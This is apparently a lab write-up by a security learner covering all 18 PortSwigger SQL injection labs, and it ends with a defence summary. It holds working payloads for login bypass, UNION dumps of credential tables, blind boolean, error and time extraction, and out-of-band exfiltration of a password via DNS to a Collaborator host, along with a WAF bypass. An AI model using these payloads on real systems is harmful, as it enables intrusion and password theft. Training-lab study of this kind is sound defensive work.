| Field | Value |
|---|---|
| **Platform** | PortSwigger Web Security Academy |
| **Topic** | SQL injection |
| **Progress** | 18 / 18 labs solved |
| **Levels** | 2 Apprentice · 16 Practitioner |
| **Tools** | Burp Suite Professional (Proxy, Repeater, Intruder, Collaborator), Hackvertor |
| **Author** | NeroPQ — NERO.SEC |
| **Date** | 2026-11-27 |

> Recovered passwords, cookies, lab hostnames and Collaborator subdomains are redacted. Payloads are shown decoded unless marked *URL-encoded*.

## Contents

1. [Topic Overview](#topic-overview)
2. [Methodology](#methodology)
3. [Cheat Sheet by Database](#cheat-sheet-by-database)
4. [Lab Index](#lab-index)
5. [Part A — Basics](#part-a--basics)
6. [Part B — Examining the Database](#part-b--examining-the-database)
7. [Part C — UNION Attacks](#part-c--union-attacks)
8. [Part D — Blind SQL Injection](#part-d--blind-sql-injection)
9. [Part E — Out-of-Band (OAST)](#part-e--out-of-band-oast)
10. [Part F — Filter Bypass](#part-f--filter-bypass)
11. [Pitfalls I Hit](#pitfalls-i-hit)
12. [Defence Summary](#defence-summary)
13. [References](#references)

---

## Topic Overview

SQL injection happens when user input is concatenated into a SQL statement and ends up changing the query's structure instead of being treated as data. The 18 labs move from cases where the result is printed on the page to cases where the application gives no visible response at all:

| Family | How data comes back | Labs |
|---|---|---|
| Classic in-band | Query result changes the page | 1–2 |
| UNION / enumeration | Injected rows rendered in the page | 3–10 |
| Blind — boolean | Page content differs (true/false) | 11 |
| Blind — error | HTTP 500 vs 200, or verbose error text | 12–13 |
| Blind — time | Response delay | 14–15 |
| Out-of-band | DNS/HTTP request to an external server | 16–17 |
| Filter bypass | In-band, after evading a WAF | 18 |

All of them end the same way: dump `administrator`'s password from the `users` table and log in.

## Methodology

```
1. Find the injection point   →  ' breaks it, '' or '-- fixes it
2. Identify the side channel  →  output? content diff? error? delay? nothing?
3. Fingerprint the DB         →  version query / syntax that only one engine accepts
4. Shape the query            →  column count, text columns (UNION) or oracle (blind)
5. Enumerate                  →  tables → columns
6. Extract                    →  administrator's password
7. Log in                     →  lab solved
```

## Cheat Sheet by Database

| Capability | Oracle | Microsoft SQL Server | PostgreSQL | MySQL |
|---|---|---|---|---|
| Comment | `--` | `--` | `--` | `#` or `-- ` (space) |
| Concatenation | `'a'\|\|'b'` | `'a'+'b'` | `'a'\|\|'b'` | `CONCAT('a','b')` |
| Substring | `SUBSTR(s,1,1)` | `SUBSTRING(s,1,1)` | `SUBSTRING(s,1,1)` | `SUBSTRING(s,1,1)` |
| Version | `SELECT banner FROM v$version` | `SELECT @@version` | `SELECT version()` | `SELECT @@version` |
| Tables | `all_tables` | `information_schema.tables` | `information_schema.tables` | `information_schema.tables` |
| Columns | `all_tab_columns` | `information_schema.columns` | `information_schema.columns` | `information_schema.columns` |
| `SELECT` w/o table | `FROM dual` required | allowed | allowed | allowed |
| Delay | `dbms_pipe.receive_message(('a'),10)` | `WAITFOR DELAY '0:0:10'` | `pg_sleep(10)` | `SLEEP(10)` |
| Error trigger | `TO_CHAR(1/0)` | `1/0` | `1/(SELECT 0)` / `CAST(x AS int)` | `IF(cond,(SELECT table_name FROM information_schema.tables),'a')` |
| OOB (DNS) | `EXTRACTVALUE(xmltype(...XXE...))` | `exec master..xp_dirtree '//x.oastify.com/a'` | `copy (SELECT '') to program 'nslookup x.oastify.com'` | `LOAD_FILE('\\\\x.oastify.com\\a')` (Windows) |

Cookie encoding: `;` → `%3B`, `=` → `%3D`, space → `+`.

## Lab Index

| # | Lab | Level | Point | DB | Technique |
|---|---|---|---|---|---|
| 1 | [Retrieval of hidden data](#lab-1--sqli-in-where-clause-allowing-retrieval-of-hidden-data) | Apprentice | `category` | — | Tautology + comment |
| 2 | [Login bypass](#lab-2--sqli-allowing-login-bypass) | Apprentice | `username` | — | Comment out password |
| 3 | [DB version — Oracle](#lab-3--querying-database-type-and-version-on-oracle) | Practitioner | `category` | Oracle | `v$version` |
| 4 | [DB version — MySQL/MSSQL](#lab-4--querying-database-type-and-version-on-mysql-and-microsoft) | Practitioner | `category` | MySQL | `@@version` |
| 5 | [Listing contents — non-Oracle](#lab-5--listing-database-contents-on-non-oracle-databases) | Practitioner | `category` | PostgreSQL | `information_schema` |
| 6 | [Listing contents — Oracle](#lab-6--listing-database-contents-on-oracle) | Practitioner | `category` | Oracle | `all_tables` |
| 7 | [Number of columns](#lab-7--determining-the-number-of-columns) | Practitioner | `category` | — | `UNION SELECT NULL` |
| 8 | [Column containing text](#lab-8--finding-a-column-containing-text) | Practitioner | `category` | — | String probing |
| 9 | [Data from other tables](#lab-9--retrieving-data-from-other-tables) | Practitioner | `category` | — | UNION dump |
| 10 | [Multiple values in one column](#lab-10--retrieving-multiple-values-in-a-single-column) | Practitioner | `category` | PostgreSQL | `\|\|` concat |
| 11 | [Conditional responses](#lab-11--blind-sqli-with-conditional-responses) | Practitioner | Cookie | PostgreSQL | Boolean + Intruder |
| 12 | [Conditional errors](#lab-12--blind-sqli-with-conditional-errors) | Practitioner | Cookie | Oracle | `CASE` + `1/0` |
| 13 | [Visible error-based](#lab-13--visible-error-based-sqli) | Practitioner | Cookie | PostgreSQL | `CAST` error leak |
| 14 | [Time delays](#lab-14--blind-sqli-with-time-delays) | Practitioner | Cookie | PostgreSQL | `pg_sleep` |
| 15 | [Time delays + retrieval](#lab-15--blind-sqli-with-time-delays-and-information-retrieval) | Practitioner | Cookie | PostgreSQL | `CASE` + `pg_sleep` |
| 16 | [Out-of-band interaction](#lab-16--blind-sqli-with-out-of-band-interaction) | Practitioner | Cookie | Oracle | XXE → DNS |
| 17 | [Out-of-band exfiltration](#lab-17--blind-sqli-with-out-of-band-data-exfiltration) | Practitioner | Cookie | Oracle | XXE + subquery in hostname |
| 18 | [Filter bypass via XML encoding](#lab-18--sqli-with-filter-bypass-via-xml-encoding) | Practitioner | XML `storeId` | PostgreSQL | Hex entities (Hackvertor) |

---

## Part A — Basics

### Lab 1 — SQLi in WHERE clause allowing retrieval of hidden data

`Apprentice` · `GET /filter?category=` · Solved

**Goal:** show unreleased products.

**Backend query:**
```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

**Payload:**
```
/filter?category=Gifts'+OR+1=1--
```

**Why it works:** `OR 1=1` makes every row match, and `--` comments out `AND released = 1`.

**Takeaway:** a hidden-data filter written inside a SQL string is not access control.

---

### Lab 2 — SQLi allowing login bypass

`Apprentice` · `POST /login` · Solved

**Goal:** log in as `administrator` without knowing the password.

**Payload (username field):**
```
administrator'--
```

```sql
SELECT * FROM users WHERE username = 'administrator'--' AND password = '...'
```

**Why it works:** the password check is turned into a comment.

**Takeaway:** check passwords in code against a hash, not inside the SQL `WHERE` clause.

---

## Part B — Examining the Database

### Lab 3 — Querying database type and version on Oracle

`Practitioner` · `category` · Oracle · Solved

**Steps:**
1. Confirm 2 text columns. Oracle needs `FROM dual`:
   ```sql
   ' UNION SELECT 'a','b' FROM dual--
   ```
2. Read the banner:
   ```sql
   ' UNION SELECT BANNER, NULL FROM v$version--
   ```

**Takeaway:** if `UNION SELECT 'a','b'--` fails but works with `FROM dual`, the database is Oracle.

---

### Lab 4 — Querying database type and version on MySQL and Microsoft

`Practitioner` · `category` · MySQL · Solved

**Steps:**
1. Confirm columns. MySQL needs `#` (URL-encoded `%23`):
   ```
   '+UNION+SELECT+'a','b'%23
   ```
2. Read the version:
   ```
   '+UNION+SELECT+@@version,NULL%23
   ```

**Takeaway:** on MySQL, `--` only works when followed by a space. `%23` is safer.

---

### Lab 5 — Listing database contents on non-Oracle databases

`Practitioner` · `category` · PostgreSQL · Solved

**Goal:** the table and column names are randomised, so find them first.

**Steps:**
```sql
' UNION SELECT table_name, NULL FROM information_schema.tables--
' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users_xxxxxx'--
' UNION SELECT username_xxxxxx, password_xxxxxx FROM users_xxxxxx--
```

**Takeaway:** `information_schema` is the map of the database on every engine except Oracle.

---

### Lab 6 — Listing database contents on Oracle

`Practitioner` · `category` · Oracle · Solved

**Steps:**
```sql
' UNION SELECT table_name, NULL FROM all_tables--
' UNION SELECT column_name, NULL FROM all_tab_columns WHERE table_name='USERS_XXXXXX'--
' UNION SELECT USERNAME_XXXXXX, PASSWORD_XXXXXX FROM USERS_XXXXXX--
```

**Takeaway:** Oracle stores names in UPPERCASE, so the `table_name` filter must match the case.

---

## Part C — UNION Attacks

### Lab 7 — Determining the number of columns

`Practitioner` · `category` · Solved

**Steps:** add `NULL`s until the error disappears:
```sql
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--      ← success (3 columns)
```
Alternative: `' ORDER BY 1--`, `' ORDER BY 2--`, … until an error appears.

**Why `NULL`:** it converts to any type, so type mismatches don't hide the right column count.

---

### Lab 8 — Finding a column containing text

`Practitioner` · `category` · Solved

**Steps:** move the lab's string through each position:
```sql
' UNION SELECT 'abcdef',NULL,NULL--
' UNION SELECT NULL,'abcdef',NULL--   ← rendered → text column
' UNION SELECT NULL,NULL,'abcdef'--
```

**Takeaway:** only text-compatible columns can carry usernames and passwords.

---

### Lab 9 — Retrieving data from other tables

`Practitioner` · `category` · Solved

**Payload:**
```sql
' UNION SELECT username, password FROM users--
```

**Result:** the `users` table is printed instead of products, and I logged in as `administrator`.

---

### Lab 10 — Retrieving multiple values in a single column

`Practitioner` · `category` · PostgreSQL · Solved

**Payload:** only one text column, so concatenate:
```sql
' UNION SELECT NULL, username || '~' || password FROM users--
```

**Takeaway:** the concatenation syntax depends on the engine (see the cheat sheet).

---

## Part D — Blind SQL Injection

### Lab 11 — Blind SQLi with conditional responses

`Practitioner` · `Cookie: TrackingId` · Solved

**Oracle:** the page shows **"Welcome back"** when the query returns a row.

**Steps:**
1. Confirm the oracle:
   ```sql
   TrackingId=xyz' AND '1'='1     → Welcome back
   TrackingId=xyz' AND '1'='2     → nothing
   ```
2. Find the password length (increase `n` until "Welcome back" disappears; result: **20**):
   ```sql
   xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>n)='a'--
   ```
3. Extract with Intruder (**Cluster bomb**):
   ```sql
   xyz' AND (SELECT SUBSTRING(password,§1§,1) FROM users WHERE username='administrator')='§a§'--
   ```
   | Set | Values |
   |---|---|
   | 1 | 1 – 20 |
   | 2 | `a-z0-9` |

   Settings → **Grep – Match** `Welcome back`, then sort by that column.
4. Rebuild the password by position and log in.

**Takeaway:** a one-bit difference in the response is enough to read the whole database.

---

### Lab 12 — Blind SQLi with conditional errors

`Practitioner` · `Cookie: TrackingId` · Oracle · Solved

**Oracle:** HTTP **500** when the SQL raises an error, 200 otherwise.

**Steps:**
1. Confirm valid syntax:
   ```sql
   xyz'||(SELECT '' FROM dual)||'                       → 200
   ```
2. Turn the condition into an error:
   ```sql
   xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'   → 500
   xyz'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'   → 200
   ```
3. Extract with Intruder (filter on status 500):
   ```sql
   xyz'||(SELECT CASE WHEN SUBSTR(password,§1§,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
   ```

**Takeaway:** `CASE` only evaluates `1/0` when the condition is true, so the error works as a boolean signal.

---

### Lab 13 — Visible error-based SQLi

`Practitioner` · `Cookie: TrackingId` · PostgreSQL · Solved

**Payload:**
```sql
TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

**Result:**
```
ERROR: invalid input syntax for type integer: "<password>"
```

**Notes:**
- The cookie has a length limit, so delete the original TrackingId value to make room.
- `LIMIT 1` is needed because the subquery must return exactly one row (the first row is `administrator`).

**Takeaway:** verbose error messages turn blind SQLi into in-band SQLi.

---

### Lab 14 — Blind SQLi with time delays

`Practitioner` · `Cookie: TrackingId` · PostgreSQL · Solved

**Payload:**
```sql
TrackingId=x'||pg_sleep(10)--
```

**Result:** the response takes ~10 s, so the database is PostgreSQL and the parameter is injectable.

---

### Lab 15 — Blind SQLi with time delays and information retrieval

`Practitioner` · `Cookie: TrackingId` · PostgreSQL · Solved

**Payload** (stacked query, `;` → `%3B`):
```sql
x'%3BSELECT CASE WHEN (username='administrator' AND SUBSTRING(password,§1§,1)='§a§') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
```

**Intruder:**
- Use a resource pool with **1 concurrent request**, so parallel requests don't distort the timing.
- Add the **Response received** column and sort by it. The ~10 s responses are the correct characters.

**Takeaway:** time is the last side channel left when the response looks identical in every case.

---

## Part E — Out-of-Band (OAST)

### Lab 16 — Blind SQLi with out-of-band interaction

`Practitioner` · `Cookie: TrackingId` · Oracle · Solved

**Situation:** the query runs **asynchronously**. The response never changes, so content, error and timing signals don't work.

**Payload** (*URL-encoded*, the request I used):
```
TrackingId=<original>'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//<COLLABORATOR>.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--
```

Decoded:
```sql
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://<COLLABORATOR>.oastify.com/"> %remote;]>'),'/l') FROM dual--
```

**What happened:**
1. The response was a normal 200 page that still said *Not solved*. This is expected because the query runs after the response is sent.
2. Collaborator → **Poll now** showed **4 DNS lookups** (AAAA) of my payload domain, from the lab's cloud resolvers.
3. After reloading the page, the lab was **Solved**.

**Why it works:** `xmltype()` parses the XML, and resolving the external parameter entity `%remote` forces a DNS lookup.

---

### Lab 17 — Blind SQLi with out-of-band data exfiltration

`Practitioner` · `Cookie: TrackingId` · Oracle · Solved

**Payload:** same as Lab 16, with the password concatenated into the hostname:
```sql
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.<COLLABORATOR>.oastify.com/"> %remote;]>'),'/l') FROM dual--
```

*URL-encoded:*
```
TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.<COLLABORATOR>.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--
```

**Reading the result:**
- Select a **DNS** interaction coming from the lab's resolvers → **Description**. The domain looks like `<password>.<COLLABORATOR>.oastify.com`.
- ⚠️ The **Response from Collaborator** tab of an HTTP interaction holds a random token that Collaborator returns. It is **not** the password.
- ⚠️ HTTP interactions from my own IP were my client contacting the domain, not the database.

**Takeaway:** one request returned all 20 characters. Lab 11 needed about 720 Intruder requests (20 × 36) for the same result.

---

## Part F — Filter Bypass

### Lab 18 — SQLi with filter bypass via XML encoding

`Practitioner` · `POST /product/stock` (XML) · Solved

**Request:**
```xml
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
```

**Steps:**
1. `<storeId>1+1</storeId>` returns the stock of store 2, so the value is evaluated as SQL.
2. `UNION SELECT ...` returns **"Attack detected"** because a WAF blocks it.
3. Encode the payload with **Hackvertor** → *Encode* → `hex_entities`:
   ```xml
   <storeId><@hex_entities>1 UNION SELECT username || '~' || password FROM users<@/hex_entities></storeId>
   ```
4. The response lists `username~password` rows. Log in as `administrator`.

**Why it works:** the WAF checks the raw body and sees `&#x55;&#x4e;...`, not `UNION`. The XML parser decodes the entities afterwards, before the value reaches SQL.

**Takeaway:** a WAF that decodes input differently from the application can always be bypassed.

---

## Pitfalls I Hit

| Lab | Mistake | Fix |
|---|---|---|
| 11 | `LENGTH (password>1)` — took the length of a boolean | `LENGTH(password)>1` |
| 11 | Only 15/20 characters found at first | Digits were further down the sorted results; make sure `0-9` is in the payload set |
| 16 | Panicked at *Not solved* in the response | Async query: poll Collaborator, then reload |
| 17 | Took the Collaborator HTTP response token for the password | Read the **DNS** interaction → Description |
| 17 | Looked at HTTP interactions from my own IP | Filter on DNS and check the source IP |
| All cookie labs | Unencoded `;` cut the cookie | `%3B`; also `=` → `%3D` |

## Defence Summary

| Control | Stops |
|---|---|
| **Parameterised queries** (prepared statements) | All 18 labs — this is the root-cause fix |
| Allowlist for identifiers (`ORDER BY`, table names) | Injection where parameters can't be used |
| Least-privilege DB account | Schema enumeration, cross-table dumps |
| Generic error pages | Lab 13-style error leaks |
| Egress filtering on DB hosts + XXE disabled | Labs 16–17 out-of-band exfiltration |
| Salted, slow password hashing | Dumped passwords being usable directly |
| WAF / monitoring | Defence in depth only — Lab 18 shows it can be bypassed |

## References

- PortSwigger — SQL injection: https://portswigger.net/web-security/sql-injection
- PortSwigger — SQL injection cheat sheet: https://portswigger.net/web-security/sql-injection/cheat-sheet
- PortSwigger — Blind SQL injection: https://portswigger.net/web-security/sql-injection/blind
- PortSwigger — Burp Collaborator: https://portswigger.net/burp/documentation/collaborator
- OWASP — SQL Injection Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
